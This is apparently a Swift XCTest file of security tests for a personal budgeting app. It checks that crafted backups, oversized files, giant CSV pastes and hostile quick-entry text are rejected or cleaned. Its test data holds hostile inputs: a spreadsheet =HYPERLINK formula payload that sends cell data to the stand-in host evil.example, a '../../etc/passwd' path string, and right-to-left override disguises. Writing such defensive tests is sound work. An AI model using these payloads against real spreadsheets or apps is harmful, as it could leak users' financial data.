import XCTest
import SwiftData
@testable import Tipa

/// Each test plays an attacker: it feeds the app something hostile through one of its real entry points
/// (backup file, CSV/paste import, quick entry / Siri text, exported files) and checks the defence holds.
@MainActor
final class AttackTests: XCTestCase {
    private func freshSettings() -> AppSettings {
        AppSettings(defaults: UserDefaults(suiteName: "tipa.attack.\(UUID().uuidString)")!)
    }
    private let day = Calendar.app.date(from: DateComponents(year: 2026, month: 12, day: 5, hour: 12))!
    private let disguise = "\u{202E}gnp.exe\u{202C}\u{200B}"   // right-to-left override + zero-width space

    // Attack 1: a crafted "backup" that tries to corrupt the books: absurd and negative money, an invalid payday,
    // unknown categories and states, disguised and oversized text.
    func testCraftedBackupCannotCorruptTheBooks() throws {
        typealias B = DataPort.Backup
        defer { Money.symbol = "₪" }   // the restore below changes the global currency symbol
        let longTitle = String(repeating: "A", count: 5_000) + "\n" + disguise
        var evil = B(cycleBudget: 1e308, paydayDay: 99,
                     expenses: [
                        .init(amount: -500, title: "negative expense = free money", categoryID: "eatout", date: day, note: "", holdRaw: 0),
                        .init(amount: 1e300, title: "overflow", categoryID: "eatout", date: day, note: "", holdRaw: 0),
                        .init(amount: 25, title: longTitle, categoryID: "../../etc/passwd", date: day, note: String(repeating: "n", count: 9_000), holdRaw: 99),
                        .init(amount: 14, title: "coffee", categoryID: "eatout", date: day, note: "", holdRaw: 0),
                     ],
                     charges: [.init(name: "x", amount: 1e12, billingDay: -4, isSubscription: true, cancelBy: nil, isActive: true, includeInBudget: true, note: ""),
                               .init(name: disguise + "gym", amount: 75, billingDay: 400, isSubscription: true, cancelBy: nil, isActive: true, includeInBudget: true, note: "")],
                     debts: [.init(name: "loan", originalBalance: -1, balance: -100, monthlyPayment: 1e300, annualRate: 1e9, paymentDay: 400)],
                     goals: [.init(name: "trip", emoji: String(repeating: "✈️", count: 50), target: 1e300, saved: -5, monthly: -1, deadline: nil)],
                     wishes: [.init(title: "tv", amount: 3_000, createdAt: day, decideAfter: day, stateRaw: 77),
                              .init(title: "yacht", amount: -1, createdAt: day, decideAfter: day, stateRaw: 0)])
        evil.closedDays = ["2026-12-01", "not a day", String(repeating: "9", count: 4_000)]
        evil.learned = ["coffee": "no-such-category", "falafel": "eatout"]
        evil.currencySymbol = String(repeating: "$", count: 500)
        evil.tripCurrency = "XXX"
        evil.tripRate = -3

        // Through the same path as a real file: encode, decode, restore.
        let file = try DataPort.encode(evil)
        let box = Persistence.make(inMemory: true)
        let s = freshSettings()
        let restored = DataPort.restore(try DataPort.decode(file), into: box.mainContext, settings: s)

        XCTAssertEqual(restored, 2, "negative and overflowing amounts are dropped")
        XCTAssertLessThanOrEqual(s.cycleBudget, InputGuard.maxAmount)
        XCTAssertEqual(s.paydayDay, 31)
        XCTAssertEqual(s.closedDays, ["2026-12-01"])
        XCTAssertEqual(s.learned, ["falafel": "eatout"])
        XCTAssertLessThanOrEqual(s.currencySymbol.count, 4)
        XCTAssertEqual(s.tripCurrency, "")
        XCTAssertEqual(s.tripRate, 0)

        let expenses = try box.mainContext.fetch(FetchDescriptor<Expense>())
        let odd = try XCTUnwrap(expenses.first { $0.amount == 25 })
        XCTAssertEqual(odd.title.count, InputGuard.maxTitle)
        XCTAssertLessThanOrEqual(odd.note.count, InputGuard.maxNote)
        XCTAssertEqual(odd.categoryID, "other")
        XCTAssertEqual(odd.holdRaw, 0)

        let charges = try box.mainContext.fetch(FetchDescriptor<FixedCharge>())
        XCTAssertEqual(charges.count, 1)
        XCTAssertEqual(charges.first?.name, "gnp.exegym", "direction override and zero-width characters are stripped")
        XCTAssertEqual(charges.first?.billingDay, 31)

        let debt = try XCTUnwrap(try box.mainContext.fetch(FetchDescriptor<Debt>()).first)
        XCTAssertEqual(debt.balance, 0); XCTAssertLessThanOrEqual(debt.annualRate, 100); XCTAssertEqual(debt.paymentDay, 31)
        let goal = try XCTUnwrap(try box.mainContext.fetch(FetchDescriptor<Goal>()).first)
        XCTAssertEqual(goal.saved, 0); XCTAssertLessThanOrEqual(goal.target, InputGuard.maxAmount); XCTAssertLessThanOrEqual(goal.emoji.count, 4)
        let wishes = try box.mainContext.fetch(FetchDescriptor<WishItem>())
        XCTAssertEqual(wishes.count, 1); XCTAssertEqual(wishes.first?.stateRaw, 0)

        // The number the whole app is about must still be a real number.
        let snap = BudgetMath.snapshot(expenses: expenses, charges: charges, settings: s)
        XCTAssertTrue(snap.leftToday.isFinite && snap.leftInCycle.isFinite && snap.todayAllowance.isFinite)
    }

    // Attack 2: a huge file meant to exhaust memory.
    func testOversizedBackupIsRefusedBeforeParsing() {
        XCTAssertThrowsError(try DataPort.decode(Data(count: InputGuard.maxBackupBytes + 1)))
    }

    // Attack 3: a merchant name that becomes a live formula when the exported CSV is opened in a spreadsheet.
    func testFormulaInjectionIsDefusedInExport() {
        let payload = "=HYPERLINK(\"http://evil.example/?d=\"&A1,\"click\")"
        let csv = DataPort.csv([(day, 10, payload, "other", "counted", "@SUM(1+1)"), (day, 5, "+972 call", "other", "counted", "-2+3")])
        for line in csv.split(whereSeparator: \.isNewline).dropFirst() {
            for cell in CSVImport.split(String(line), delimiter: ",").dropFirst(2) {
                XCTAssertFalse(["=", "+", "-", "@"].contains(cell.prefix(1)), "cell would run as a formula: \(cell)")
            }
        }
        // …and the original text survives a round trip back into the app.
        XCTAssertEqual(Set(CSVImport.parse(csv).rows.map(\.title)), [payload, "+972 call"])
    }

    // Attack 4: a paste with far more rows than anyone has, to freeze the app.
    func testGiantPasteIsBounded() {
        let text = (0..<20_000).map { "2026-12-0\(1 + $0 % 9),item \($0),\(1 + $0 % 90)" }.joined(separator: "\n")
        let started = Date()
        let r = CSVImport.parse(text)
        XCTAssertLessThanOrEqual(r.rows.count, InputGuard.maxImportRows + 1)
        XCTAssertGreaterThanOrEqual(r.skipped, 20_000 - InputGuard.maxImportRows - 1, "the rest is reported, not silently dropped")
        XCTAssertLessThan(Date().timeIntervalSince(started), 20)
    }

    // Attack 5: imported rows with disguised names and absurd amounts.
    func testImportedRowsAreCleaned() {
        let r = CSVImport.parse("2026-12-05,\(disguise)bank refund,40\n2026-12-05,jackpot,99999999999\n2026-12-05,\(String(repeating: "x", count: 900)),12")
        XCTAssertEqual(r.rows.count, 2, "the absurd amount is skipped")
        XCTAssertEqual(r.skipped, 1)
        XCTAssertTrue(r.rows.contains { $0.title == "gnp.exebank refund" })
        XCTAssertTrue(r.rows.allSatisfy { $0.title.count <= InputGuard.maxTitle && $0.amount <= InputGuard.maxAmount })
    }

    // Attack 6: hostile text through the quick entry or the Siri shortcut (any app can hand text to a shortcut).
    func testHostileQuickEntryText() {
        let s = freshSettings()
        let started = Date()
        let flood = QuickParser.parse(String(repeating: "9", count: 200_000))
        XCTAssertLessThan(Date().timeIntervalSince(started), 5, "input length is capped before parsing")
        XCTAssertNil(s.resolved(flood), "a 300-digit amount is not money")
        XCTAssertNil(s.resolved(QuickParser.parse("tv 99999999999")))
        XCTAssertNil(s.resolved(QuickParser.parse("refund -50")).flatMap { $0.amount < 0 ? $0 : nil }, "an amount can never be negative")
        XCTAssertEqual(s.resolved(QuickParser.parse("coffee 14"))?.amount, 14)
        // Trip mode cannot be used to multiply an amount past the ceiling.
        s.tripCurrency = "EUR"; s.tripRate = 100_000
        XCTAssertNil(s.resolved(QuickParser.parse("car 9000000 eur")))
        XCTAssertEqual(InputGuard.title("pay\u{0000}pal\u{202E}\n\tinvoice"), "paypalinvoice")
    }

    // Attack 7: someone with access to the phone's files looks for old exports of your finances.
    func testOldExportsAreRemoved() throws {
        let fm = FileManager.default
        let dir = fm.temporaryDirectory.appendingPathComponent("attack-\(UUID().uuidString)")
        try fm.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? fm.removeItem(at: dir) }
        let old = dir.appendingPathComponent("tipa-backup-2026-12-01.json")
        let fresh = dir.appendingPathComponent("tipa-expenses-2026-12-05.csv")
        let foreign = dir.appendingPathComponent("someone-elses.txt")
        for u in [old, fresh, foreign] { try Data("x".utf8).write(to: u) }
        let twoHoursAgo = Date().addingTimeInterval(-7_200)
        try fm.setAttributes([.modificationDate: twoHoursAgo], ofItemAtPath: old.path)
        try fm.setAttributes([.modificationDate: twoHoursAgo], ofItemAtPath: foreign.path)

        XCTAssertEqual(InputGuard.purgeExports(in: dir), 1)
        XCTAssertFalse(fm.fileExists(atPath: old.path), "an export older than an hour is deleted")
        XCTAssertTrue(fm.fileExists(atPath: fresh.path), "one the user may still be sharing is kept")
        XCTAssertTrue(fm.fileExists(atPath: foreign.path), "files that aren't ours are never touched")
    }
}
